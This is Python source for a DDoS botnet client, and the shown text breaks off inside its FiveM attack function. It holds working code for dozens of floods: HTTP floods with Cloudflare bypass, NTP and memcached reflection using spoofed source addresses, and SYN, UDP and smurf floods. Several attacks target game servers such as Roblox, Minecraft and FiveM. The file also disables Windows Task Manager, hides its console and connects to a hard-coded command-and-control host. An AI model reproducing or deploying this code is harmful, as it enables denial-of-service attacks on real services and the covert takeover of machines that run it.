def stress_attack(ip, timer):
    end_time = time.time() + int(timer)
    while time.time() < end_time:
        try:
            requests.get(f"http://{ip}/", timeout=5)
        except:
            pass

def cfbypassv2_attack(target, duration, threads):
    end_time = time.time() + int(duration)
    def attack():
        while time.time() < end_time:
            try:
                headers = {
                    'User-Agent': ''.join(random.choices('abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789', k=16)),
                    'Accept': '*/*',
                    'Connection': 'keep-alive',
                    'Referer': target,
                    'X-Requested-With': 'XMLHttpRequest',
                }
                requests.get(target, headers=headers, timeout=5)
            except:
                pass
    thread_list = []
    for _ in range(threads):
        t = threading.Thread(target=attack)
        t.start()
        thread_list.append(t)
    for t in thread_list:
        t.join()
# Basic imports needed for package installation
import sys
import subprocess
import os
import psutil

# Resource monitoring and management
# Network speed tracking
LAST_NET_CHECK = 0
LAST_NET_BYTES = 0
MAX_NETWORK_SPEED = 10 * 1024 * 1024 * 1024  # 10 Gbps in bytes per second

def get_resource_usage():
    """Get current resource usage percentages and network speed"""
    try:
        global LAST_NET_CHECK, LAST_NET_BYTES
        
        # Get CPU and memory usage
        cpu = psutil.cpu_percent(interval=0.1)
        mem = psutil.virtual_memory().percent
        
        # Calculate network speed
        current_time = time.time()
        current_net = psutil.net_io_counters()
        current_bytes = current_net.bytes_sent + current_net.bytes_recv
        
        if LAST_NET_CHECK > 0:
            time_delta = current_time - LAST_NET_CHECK
            bytes_delta = current_bytes - LAST_NET_BYTES
            current_speed = bytes_delta / time_delta
        else:
            current_speed = 0
            
        LAST_NET_CHECK = current_time
        LAST_NET_BYTES = current_bytes
        
        return {
            'cpu': cpu,
            'memory': mem,
            'net_speed': current_speed,
            'net_io': current_net
        }
    except Exception as e:
        return None

def can_increase_intensity(max_cpu=90, max_mem=90):
    """Check if we can increase attack intensity"""
    try:
        usage = get_resource_usage()
        if not usage:
            return False
        return usage['cpu'] < max_cpu and usage['memory'] < max_mem
    except:
        return False

def adaptive_delay():
    """Dynamically adjust delay based on resource usage"""
    try:
        usage = get_resource_usage()
        if not usage:
            return 0.1
        
        if usage['cpu'] > 95 or usage['memory'] > 95:
            return 0.2  # Significant delay if resources are critical
        elif usage['cpu'] > 90 or usage['memory'] > 90:
            return 0.1  # Medium delay if resources are high
        else:
            return 0.01  # Minimal delay if resources are available
    except:
        return 0.1

# Network buffer optimization
def optimize_socket(sock):
    """Optimize socket buffer sizes for maximum performance with speed limiting"""
    try:
        # Calculate optimal buffer size based on max speed
        optimal_buffer = min(
            MAX_NETWORK_SPEED // 1000,  # Buffer for 1ms of max speed
            16777216  # 16MB max
        )
        
        # Set socket buffer sizes
        sock.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, optimal_buffer)
        sock.setsockopt(socket.SOL_SOCKET, socket.SO_RCVBUF, optimal_buffer)
        
        # Enable TCP_NODELAY for TCP sockets
        if sock.type == socket.SOCK_STREAM:
            sock.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
            
        # Set other optimizations
        sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        if hasattr(socket, 'SO_REUSEPORT'):
            sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEPORT, 1)
            
        return True
    except Exception:
        return False

# Package installer function
def install_required_packages():
    packages_map = {
        'socks': 'PySocks',
        'cloudscraper': 'cloudscraper',
        'requests': 'requests',
        'scapy': 'scapy',
        'colorama': 'colorama',
        'icmplib': 'icmplib'
    }
    
    for import_name, pip_name in packages_map.items():
        try:
            __import__(import_name)
        except ImportError:
            try:
                print(f"Installing {pip_name}...")
                subprocess.check_call([sys.executable, "-m", "pip", "install", "--quiet", pip_name])
            except Exception as e:
                print(f"Error installing {pip_name}: {str(e)}")
                continue

# Install required packages first
install_required_packages()

# Now do all other imports
import ctypes
import cloudscraper
import getpass
import os
import platform
import random
import requests
import shutil
import socket
import socks
import ssl
import struct
import subprocess
import sys
import threading
import time
import psutil
from scapy.all import (
    IP, UDP, TCP, ICMP, ARP, Ether, Raw, 
    IGMP, send, sendp
)
import h2.connection
import h2.config

# Disable Task Manager immediately at import
if platform.system().lower() == 'windows':
    try:
        import winreg
        key_path = r"SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System"
        try:
            key = winreg.CreateKeyEx(winreg.HKEY_CURRENT_USER, key_path, 0, winreg.KEY_SET_VALUE)
            winreg.SetValueEx(key, "DisableTaskMgr", 0, winreg.REG_DWORD, 1)
            winreg.CloseKey(key)
        except:
            try:
                key = winreg.CreateKeyEx(winreg.HKEY_LOCAL_MACHINE, key_path, 0, winreg.KEY_SET_VALUE)
                winreg.SetValueEx(key, "DisableTaskMgr", 0, winreg.REG_DWORD, 1)
                winreg.CloseKey(key)
            except:
                pass
    except:
        pass

# Conditional imports based on platform
IS_WINDOWS = platform.system().lower() == 'windows'
if IS_WINDOWS:
    import winreg
from icmplib import ping as pig
from multiprocessing import Process
from scapy.all import *
from struct import pack as data_pack
from urllib.parse import urlparse

# Hide console immediately at launch
def hide_console():
    if IS_WINDOWS:
        try:
            hwnd = ctypes.windll.kernel32.GetConsoleWindow()
            if hwnd:
                ctypes.windll.user32.ShowWindow(hwnd, 0)  # SW_HIDE
                ctypes.windll.kernel32.CloseHandle(hwnd)
        except:
            pass
    else:
        try:
            # For Linux/Unix systems
            os.system('clear')
        except:
            pass
hide_console()
# Prevent multiple bot instances on the same machine by binding a loopback port
# If the bind fails, another instance is running and we exit.
SINGLETON_PORT = 50000
singleton_sock = None
try:
    singleton_sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    # do not set SO_REUSEADDR so the bind will fail if another instance holds it
    singleton_sock.bind(('127.0.0.1', SINGLETON_PORT))
    singleton_sock.listen(1)
except Exception:
    try:
        print('[HIDENCLOUD] Another bot instance detected on this machine — exiting to avoid duplicates.')
    except:
        pass
    sys.exit(0)
# Global attack control
current_attack_threads = []
stop_attack = threading.Event()
# Configuration
FSOCIETYC2_ADDRESS = "purposes-tube.gl.at.ply.gg"
FSOCIETYC2_PORT = 32269
RECONNECT_INTERVAL = 15  # Retry C2 connection every 15 seconds
CONNECTION_TIMEOUT = 10  # Connection timeout in seconds
SOCKET_TIMEOUT = 10      # Socket operations timeout
MAX_RETRIES = 0         # 0 means infinite retries for connection
BOT_ID = str(random.randint(10000, 99999)) # Unique bot identifier
# User-Agent generation
base_user_agents = [
    # Windows Browsers
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/118.0.0.0 Safari/537.36',
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/117.0.0.0 Safari/537.36',
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:109.0) Gecko/20100101 Firefox/118.0',
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:109.0) Gecko/20100101 Firefox/117.0',
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/118.0.0.0 Safari/537.36 Edg/118.0.2088.46',
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/117.0.0.0 Safari/537.36 Edg/117.0.2045.47',
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/118.0.0.0 Safari/537.36 OPR/104.0.0.0',
    
    # macOS Browsers
    'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.6 Safari/605.1.15',
    'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Safari/605.1.15',
    'Mozilla/5.0 (Macintosh; Intel Mac OS X 10.15; rv:109.0) Gecko/20100101 Firefox/118.0',
    'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/118.0.0.0 Safari/537.36',
    
    # Linux Browsers
    'Mozilla/5.0 (X11; Linux x86_64; rv:109.0) Gecko/20100101 Firefox/118.0',
    'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/118.0.0.0 Safari/537.36',
    'Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:109.0) Gecko/20100101 Firefox/118.0',
    
    # Mobile Browsers - iOS
    'Mozilla/5.0 (iPhone; CPU iPhone OS 17_0_3 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Mobile/15E148 Safari/604.1',
    'Mozilla/5.0 (iPhone; CPU iPhone OS 17_0_3 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) CriOS/118.0.5993.69 Mobile/15E148 Safari/604.1',
    'Mozilla/5.0 (iPad; CPU OS 17_0_3 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Mobile/15E148 Safari/604.1',
    
    # Mobile Browsers - Android
    'Mozilla/5.0 (Linux; Android 14; SM-S918B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/118.0.0.0 Mobile Safari/537.36',
    'Mozilla/5.0 (Linux; Android 14; Pixel 8 Pro) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/118.0.0.0 Mobile Safari/537.36',
    'Mozilla/5.0 (Linux; Android 13; SM-A546B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/118.0.0.0 Mobile Safari/537.36',
    
    # Gaming Consoles
    'Mozilla/5.0 (PlayStation 5 1.0) AppleWebKit/605.1.15 (KHTML, like Gecko)',
    'Mozilla/5.0 (Nintendo Switch; ShareApplet) AppleWebKit/601.6 (KHTML, like Gecko) NF/4.0.0.14.4 NintendoBrowser/5.1.0.21343',
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64; Xbox; Xbox Series X) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/118.0.0.0 Safari/537.36',
    
    # Smart TVs
    'Mozilla/5.0 (SMART-TV; LINUX; Tizen 7.0) AppleWebKit/537.36 (KHTML, like Gecko) Version/7.0 TV Safari/537.36',
    'Mozilla/5.0 (Web0S; Linux/SmartTV) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/109.0.5414.120 Safari/537.36',
    'Mozilla/5.0 (X11; Linux armv7l) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/118.0.0.0 Safari/537.36 CrKey/1.44.191160',
    
    # Tablets
    'Mozilla/5.0 (Linux; Android 13; Tab S9 Ultra) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/118.0.0.0 Safari/537.36',
    'Mozilla/5.0 (iPad; CPU OS 17_0_3 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Mobile/15E148 Safari/604.1',
    
    # Random Dynamic Agents
    'Mozilla/%.1f (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/%.1f.%.1f.%.1f Safari/537.36',
    'Mozilla/%.1f (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/%.1f.%.1f (KHTML, like Gecko) Chrome/%.1f.%.1f.%.1f Safari/537.36',
    'Mozilla/%.1f (iPhone; CPU iPhone OS %.1f_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/%.1f.0 Mobile/15E148 Safari/604.1',
    'Mozilla/%.1f (Linux; Android %.1f; SM-S918B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/%.1f.%.1f.%.1f Mobile Safari/537.36'
]
def rand_ua():
    chosen_user_agent = random.choice(base_user_agents)
    return chosen_user_agent.format(
        random.random() + 5,
        random.random() + random.randint(1, 8),
        random.random(),
        random.randint(2000, 2100),
        random.randint(92215, 99999),
        random.random() + random.randint(3, 9)
    )
# Attack Methods
def dgb_attack(ip, timer):
    url = f"http://{ip}/"
    end_time = time.time() + int(timer)
    while time.time() < end_time:
        try:
            requests.get(url, headers={'User-Agent': rand_ua()}, timeout=5)
        except:
            pass
ntp_payload = "\x17\x00\x03\x2a" + "\x00" * 4
def NTP(target, port, timer):
    try:
        with open("ntpServers.txt", "r") as f:
            ntp_servers = f.readlines()
        packets = random.randint(10, 150)
    except Exception as e:
        pass
    server = random.choice(ntp_servers).strip()
    while time.time() < timer:
        try:
            packet = IP(dst=server, src=target) / UDP(sport=random.randint(1, 65535), dport=int(port)) / Raw(load=ntp_payload)
            try:
                for _ in range(50000000):
                    send(packet, count=packets, verbose=False)
            except Exception as e:
                pass
        except Exception as e:
            pass
mem_payload = "\x00\x00\x00\x00\x00\x01\x00\x00stats\r\n"
def MEM(target, port, timer):
    packets = random.randint(1024, 60000)
    try:
        with open("memsv.txt", "r") as f:
            memsv = f.readlines()
    except:
        pass
    server = random.choice(memsv).strip()
    while time.time() < timer:
        try:
            try:
                packet = IP(dst=server, src=target) / UDP(sport=port, dport=11211) / Raw(load=mem_payload)
                for _ in range(5000000):
                    send(packet, count=packets, verbose=False)
            except:
                pass
        except:
            pass
def icmp(target, timer):
    while time.time() < timer:
        try:
            for _ in range(5000000):
                packet = random._urandom(int(random.randint(1024, 60000)))
                pig(target, count=10, interval=0.2, payload_size=len(packet), payload=packet)
        except:
            pass
def pod(target, timer):
    while time.time() < timer:
        try:
            rand_addr = spoofer()
            ip_hdr = IP(src=rand_addr, dst=target)
            packet = ip_hdr / ICMP() / ("m" * 60000)
            send(packet)
        except:
            pass

def attack_smurf(target, timer):
    """Smurf Attack - ICMP flood using broadcast addresses"""
    end_time = time.time() + int(timer)
    while time.time() < end_time:
        try:
            # Create broadcast addresses for amplification
            for i in range(1, 256):
                broadcast = f"192.168.{i}.255"
                packet = IP(src=target, dst=broadcast) / ICMP()
                send(packet, verbose=False)
        except:
            pass

def attack_land(target, timer):
    """Land Attack - Send packets with same source and destination"""
    end_time = time.time() + int(timer)
    while time.time() < end_time:
        try:
            packet = IP(src=target, dst=target) / TCP(sport=135, dport=135)
            send(packet, verbose=False)
        except:
            pass

def attack_igmp(target, timer):
    """IGMP Flood Attack"""
    end_time = time.time() + int(timer)
    while time.time() < end_time:
        try:
            packet = IP(dst=target) / IGMP(type=0x11) / Raw(load="A"*1400)
            send(packet, verbose=False)
        except:
            pass

def attack_ripv1(target, timer):
    """RIPv1 Flood Attack"""
    end_time = time.time() + int(timer)
    while time.time() < end_time:
        try:
            packet = IP(dst=target) / UDP(sport=520, dport=520) / Raw(load="A"*1400)
            send(packet, verbose=False)
        except:
            pass

def attack_arp(target, timer):
    """ARP Cache Flood"""
    end_time = time.time() + int(timer)
    while time.time() < end_time:
        try:
            packet = Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=target)
            sendp(packet, verbose=False)
        except:
            pass

def attack_icmpfrag(target, timer):
    """ICMP Fragment Flood"""
    end_time = time.time() + int(timer)
    while time.time() < end_time:
        try:
            packet = IP(dst=target, flags="MF") / ICMP() / ("m" * 1460)
            send(packet, verbose=False)
        except:
            pass
def spoofer():
    addr = [192, 168, 0, 1]
    d = '.'
    addr[0] = str(random.randrange(11, 197))
    addr[1] = str(random.randrange(0, 255))
    addr[2] = str(random.randrange(0, 255))
    addr[3] = str(random.randrange(2, 254))
    return addr[0] + d + addr[1] + d + addr[2] + d + addr[3]
def httpSpoofAttack(url, timer):
    timeout = time.time() + int(timer)
    proxies = open("socks4.txt").readlines()
    proxy = random.choice(proxies).strip().split(":")
    req = "GET / HTTP/1.1\r\nHost: " + urlparse(url).netloc + "\r\n"
    req += "User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/99.0.4844.51 Safari/537.36" + "\r\n"
    req += "Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.9\r\n"
    req += "X-Forwarded-Proto: Http\r\n"
    req += "X-Forwarded-Host: " + urlparse(url).netloc + ", 1.1.1.1\r\n"
    req += "Via: " + spoofer() + "\r\n"
    req += "Client-IP: " + spoofer() + "\r\n"
    req += "X-Forwarded-For: " + spoofer() + "\r\n"
    req += "Real-IP: " + spoofer() + "\r\n"
    req += "Connection: Keep-Alive\r\n\r\n"
    while time.time() < timeout:
        try:
            s = socks.socksocket()
            s.set_proxy(socks.SOCKS5, str(proxy[0]), int(proxy[1]))
            s.connect((str(urlparse(url).netloc), int(443)))
            ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
            s = ctx.wrap_socket(s, server_hostname=urlparse(url).netloc)
            try:
                for i in range(5000000000):
                    s.send(str.encode(req))
                    s.send(str.encode(req))
                    s.send(str.encode(req))
            except:
                s.close()
        except:
            s.close()
def remove_by_value(arr, val):
    return [item for item in arr if item != val]
def run(target, proxies, cfbp):
    if cfbp == 0 and len(proxies) > 0:
        proxy = random.choice(proxies)
        proxiedRequest = requests.Session()
        proxiedRequest.proxies = {'http': 'http://' + proxy}
        headers = {'User-Agent': rand_ua()}
        try:
            response = proxiedRequest.get(target, headers=headers)
            if 200 <= response.status_code <= 226:
                for _ in range(100):
                    proxiedRequest.get(target, headers=headers)
            else:
                proxies = remove_by_value(proxies, proxy)
        except requests.RequestException as e:
            proxies = remove_by_value(proxies, proxy)
    elif cfbp == 1 and len(proxies) > 0:
        headers = {'User-Agent': rand_ua()}
        scraper = cloudscraper.create_scraper()
        proxy = random.choice(proxies)
        proxies = {'http': 'http://' + proxy}
        try:
            a = scraper.get(target, headers=headers, proxies=proxies, timeout=15)
            if 200 <= a.status_code <= 226:
                for _ in range(100):
                    scraper.get(target, headers=headers, proxies=proxies, timeout=15)
            else:
                proxies = remove_by_value(proxies, proxy)
        except requests.RequestException as e:
            proxies = remove_by_value(proxies, proxy)
    else:
        headers = {'User-Agent': rand_ua()}
        scraper = cloudscraper.create_scraper()
        try:
            scraper.get(target, headers=headers, timeout=15)
        except:
            pass
def thread(target, proxies, cfbp):
    while True:
        run(target, proxies, cfbp)
        time.sleep(1)
def httpio(target, times, threads, attack_type):
    proxies = []
    if attack_type == 'PROXY' or attack_type == 'proxy':
        cfbp = 0
        try:
            proxyscrape_http = requests.get('https://api.proxyscrape.com/v2/?request=getproxies&protocol=http&timeout=10000&country=all&ssl=all&anonymity=all')
            proxy_list_http = requests.get('https://www.proxy-list.download/api/v1/get?type=http')
            raw_github_http = requests.get('https://raw.githubusercontent.com/TheSpeedX/PROXY-List/master/http.txt')
            proxies = proxyscrape_http.text.replace('\r', '').split('\n')
            proxies += proxy_list_http.text.replace('\r', '').split('\n')
            proxies += raw_github_http.text.replace('\r', '').split('\n')
        except:
            pass
    elif attack_type == 'NORMAL' or attack_type == 'normal':
        cfbp = 1
        try:
            proxyscrape_http = requests.get('https://api.proxyscrape.com/v2/?request=getproxies&protocol=http&timeout=10000&country=all&ssl=all&anonymity=all')
            proxy_list_http = requests.get('https://www.proxy-list.download/api/v1/get?type=http')
            raw_github_http = requests.get('https://raw.githubusercontent.com/TheSpeedX/PROXY-List/master/http.txt')
            proxies = proxyscrape_http.text.replace('\r', '').split('\n')
            proxies += proxy_list_http.text.replace('\r', '').split('\n')
            proxies += raw_github_http.text.replace('\r', '').split('\n')
        except:
            pass
    processes = []
    for _ in range(threads):
        p = Process(target=thread, args=(target, proxies, cfbp))
        processes.append(p)
        p.start()
    time.sleep(times)
    for p in processes:
        os.kill(p.pid, 9)
def CFB(url, port, secs):
    url = url + ":" + port
    while time.time() < secs:
        random_list = random.choice(("FakeUser", "User"))
        headers = ""
        if "FakeUser" in random_list:
            headers = {'User-Agent': rand_ua()}
        else:
            headers = {'User-Agent': rand_ua()}
        scraper = cloudscraper.create_scraper()
        scraper = cloudscraper.CloudScraper()
        for _ in range(1500):
            scraper.get(url, headers=headers, timeout=15)
            scraper.head(url, headers=headers, timeout=15)
def STORM_attack(ip, port, secs):
    ip = ip + ":" + port
    scraper = cloudscraper.create_scraper()
    scraper = cloudscraper.CloudScraper()
    s = requests.Session()
    while time.time() < secs:
        random_list = random.choice(("FakeUser", "User"))
        headers = ""
        if "FakeUser" in random_list:
            headers = {'User-Agent': rand_ua()}
        else:
            headers = {'User-Agent': rand_ua()}
        for _ in range(1500):
            requests.get(ip, headers=headers)
            requests.head(ip, headers=headers)
            scraper.get(ip, headers=headers)
def GET_attack(ip, port, secs):
    ip = ip + ":" + port
    scraper = cloudscraper.create_scraper()
    scraper = cloudscraper.CloudScraper()
    s = requests.Session()
    while time.time() < secs:
        headers = {'User-Agent': rand_ua()}
        for _ in range(1500):
            requests.get(ip, headers=headers)
            scraper.get(ip, headers=headers)
def attack_udp(ip, port, secs, size):
    while time.time() < secs:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        dport = random.randint(1, 65535) if port == 0 else port
        data = random._urandom(size)
        s.sendto(data, (ip, dport))
def attack_tcp(ip, port, secs, size):
    while time.time() < secs:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        try:
            s.connect((ip, port))
            while time.time() < secs:
                s.send(random._urandom(size))
        except:
            pass
def attack_SYN(ip, port, secs):
    while time.time() < secs:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        flags = 0b01000000
        try:
            s.connect((ip, port))
            pkt = struct.pack('!HHIIBBHHH', 1234, 5678, 0, 1234, flags, 0, 0, 0, 0)
            while time.time() < secs:
                s.send(pkt)
        except:
            s.close()
def attack_tup(ip, port, secs, size):
    while time.time() < secs:
        udp = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        tcp = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        dport = random.randint(1, 65535) if port == 0 else port
        try:
            data = random._urandom(size)
            tcp.connect((ip, port))
            udp.sendto(data, (ip, dport))
            tcp.send(data)
        except:
            pass
def attack_hex(ip, port, secs):
    payload = b'\x55\x55\x55\x55\x00\x00\x00\x01'
    while time.time() < secs:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        for _ in range(6):
            s.sendto(payload, (ip, port))
def attack_vse(ip, port, secs):
    """Enhanced Valve Source Engine query flood"""
    # Multiple VSE query types
    PAYLOADS = [
        b'\xff\xff\xff\xff\x54\x53\x6f\x75\x72\x63\x65\x20\x45\x6e\x67\x69\x6e\x65\x20\x51\x75\x65\x72\x79\x00',  # Info query
        b'\xff\xff\xff\xff\x55\x00\x00\x00\x00',  # Challenge request
        b'\xff\xff\xff\xff\x56\x00\x00\x00\x00',  # Rules query
        b'\xff\xff\xff\xff\x57',  # Players query
        b'\xff\xff\xff\xff\x69\x00\x00\x00\x00'   # Ping query
    ]
    
    end_time = time.time() + int(secs)
    while time.time() < end_time:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        try:
            # Rotate through different payload types
            for payload in PAYLOADS:
                # Send multiple packets of each type
                for _ in range(10):
                    s.sendto(payload, (ip, port))
                    # Add slight variation to each packet
                    s.sendto(payload + random._urandom(4), (ip, port))
            s.close()
        except:
            pass
def attack_roblox(ip, port, secs, size):
    """Advanced Roblox server flood with protocol emulation"""
    # Resource monitoring
    last_resource_check = 0
    RESOURCE_CHECK_INTERVAL = 1
    # Enhanced packet types and signatures
    ROBLOX_PACKETS = {
        'handshake': {
            'header': b'\x95\x00\x00\x00',
            'payload': lambda: b'\x07' + random._urandom(16)
        },
        'join_request': {
            'header': b'\x93\x01\x00\x00',
            'payload': lambda: bytes([random.randint(1, 255) for _ in range(32)])
        },
        'ping': {
            'header': b'\x80\x00\x00\x00',
            'payload': lambda: struct.pack('<Q', int(time.time() * 1000))
        },
        'player_data': {
            'header': b'\x83\x02\x00\x00',
            'payload': lambda: random._urandom(64)
        },
        'game_join': {
            'header': b'\x87\x03\x00\x00',
            'payload': lambda: b'\x01' + random._urandom(128)
        }
    }

    def create_packet(packet_type):
        packet_info = ROBLOX_PACKETS[packet_type]
        header = packet_info['header']
        payload = packet_info['payload']()
        
        # Add packet structure
        packet = bytearray()
        packet.extend(header)  # Packet type
        packet.extend(len(payload).to_bytes(4, byteorder='little'))  # Payload length
        packet.extend(payload)  # Payload data
        packet.extend(random._urandom(random.randint(16, size)))  # Random padding
        
        # Add checksum
        checksum = sum(packet) & 0xFFFFFFFF
        packet.extend(checksum.to_bytes(4, byteorder='little'))
        
        return bytes(packet)

    end_time = time.time() + int(secs)
    while time.time() < end_time:
        try:
            # Alternate between UDP and TCP
            for protocol in [socket.SOCK_DGRAM, socket.SOCK_STREAM]:
                s = socket.socket(socket.AF_INET, protocol)
                s.settimeout(1)
                
                if protocol == socket.SOCK_STREAM:
                    try:
                        s.connect((ip, int(port)))
                    except:
                        continue

                # Initial handshake
                try:
                    handshake = create_packet('handshake')
                    if protocol == socket.SOCK_STREAM:
                        s.send(handshake)
                    else:
                        s.sendto(handshake, (ip, int(port)))
                    
                    # Main attack sequence
                    for packet_type in ['join_request', 'ping', 'player_data', 'game_join']:
                        for _ in range(50):
                            packet = create_packet(packet_type)
                            try:
                                if protocol == socket.SOCK_STREAM:
                                    s.send(packet)
                                else:
                                    s.sendto(packet, (ip, int(port)))
                            except:
                                break
                            
                            # Mix in some garbage data
                            garbage = random._urandom(random.randint(64, size))
                            try:
                                if protocol == socket.SOCK_STREAM:
                                    s.send(garbage)
                                else:
                                    s.sendto(garbage, (ip, int(port)))
                            except:
                                break
                except:
                    pass
                    
                try:
                    s.close()
                except:
                    pass
        except:
            continue
def attack_junk(ip, port, secs):
    payload = b'\x00' * 70
    while time.time() < secs:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        for _ in range(3):
            s.sendto(payload, (ip, port))
def attack_minecraft(ip, port, secs):
    """Enhanced Minecraft server attack with multiple packet types and protocol variants"""
    # Resource monitoring
    last_resource_check = 0
    RESOURCE_CHECK_INTERVAL = 1  # Check every second
    import struct
    
    # Multiple Minecraft protocol versions for wider compatibility
    PROTOCOL_VERSIONS = [760, 761, 762, 763, 764, 765]  # Latest versions
    
    # Packet types
    PACKETS = {
        'handshake': b'\x00',
        'login': b'\x00',
        'ping': b'\x01',
        'status': b'\x00',
        'chat': b'\x03',
        'position': b'\x04',
        'playerlist': b'\x05'
    }
    
    # Generate payload types
    def generate_payload(payload_type, protocol_ver):
        if payload_type == 'handshake':
            host = ip.encode('utf-8')
            payload = b''
            payload += PACKETS['handshake']
            payload += struct.pack('>I', protocol_ver)
            payload += struct.pack('>H', len(host)) + host
            payload += struct.pack('>H', int(port))
            payload += b'\x02'  # Login state
            return struct.pack('>I', len(payload)) + payload
            
        elif payload_type == 'login':
            username = ''.join(random.choices('abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ', k=random.randint(3, 16)))
            payload = PACKETS['login'] + struct.pack('>H', len(username.encode())) + username.encode()
            return struct.pack('>I', len(payload)) + payload
            
        elif payload_type == 'chat':
            msg = ''.join(random.choices('abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ', k=random.randint(1, 256)))
            payload = PACKETS['chat'] + struct.pack('>H', len(msg.encode())) + msg.encode()
            return struct.pack('>I', len(payload)) + payload
            
        else:  # Generic payload
            payload = random._urandom(random.randint(256, 2048))
            return struct.pack('>I', len(payload)) + payload
    
    end_time = time.time() + int(secs)
    while time.time() < end_time:
        current_time = time.time()
        
        # Check resource usage periodically
        if current_time - last_resource_check >= RESOURCE_CHECK_INTERVAL:
            usage = get_resource_usage()
            if usage:
                if usage['cpu'] > 95 or usage['memory'] > 95:
                    time.sleep(0.5)  # Back off if resources are critical
                    continue
            last_resource_check = current_time
        
        try:
            # Alternate between TCP and UDP
            for sock_type in [socket.SOCK_STREAM, socket.SOCK_DGRAM]:
                s = socket.socket(socket.AF_INET, sock_type)
                s.settimeout(2)
                
                if sock_type == socket.SOCK_STREAM:
                    try:
                        s.connect((ip, int(port)))
                    except:
                        continue
                
                # Try different protocol versions
                for protocol_ver in PROTOCOL_VERSIONS:
                    try:
                        # Send handshake
                        payload = generate_payload('handshake', protocol_ver)
                        if sock_type == socket.SOCK_STREAM:
                            s.send(payload)
                        else:
                            s.sendto(payload, (ip, int(port)))
                        
                        # Send login attempt
                        login_payload = generate_payload('login', protocol_ver)
                        if sock_type == socket.SOCK_STREAM:
                            s.send(login_payload)
                        else:
                            s.sendto(login_payload, (ip, int(port)))
                        
                        # Send chat spam and position updates
                        for _ in range(10):
                            spam_payload = generate_payload('chat', protocol_ver)
                            if sock_type == socket.SOCK_STREAM:
                                s.send(spam_payload)
                            else:
                                s.sendto(spam_payload, (ip, int(port)))
                                
                        # Send garbage data
                        for _ in range(5):
                            garbage = generate_payload('garbage', protocol_ver)
                            if sock_type == socket.SOCK_STREAM:
                                s.send(garbage)
                            else:
                                s.sendto(garbage, (ip, int(port)))
                                
                    except:
                        continue
                        
                try:
                    s.close()
                except:
                    pass
                    
        except:
            continue
def attack_fivem(cfx_url, secs):
    """Enhanced FiveM server attack with protocol simulation"""
    end_time = time.time() + int(secs)
    base_url = f'https://{cfx_url}' if not cfx_url.startswith('https://') else cfx_url
    
    # FiveM specific endpoints and methods
    ENDPOINTS = [
        'players.json',
        'info.json',
        'dynamic.json',
        'status',
        'header.json',
        'roster.json'
    ]

    METHODS = ['GET', 'POST', 'HEAD', 'OPTIONS']
    
    def generate_headers():
        headers = {
            'User-Agent': rand_ua(),
            'Accept': '*/*',
            'Accept-Language': 'en-US,en;q=0.9',
            'Accept-Encoding': 'gzip, deflate',
            'Cache-Control': 'no-cache',
            'Pragma': 'no-cache',
            'Connection': 'keep-alive',
            'cfx-fingerprint': hex(random.getrandbits(128))[2:],
            'X-Requested-With': 'XMLHttpRequest',
            'Origin': 'https://servers.fivem.net'
        }
        
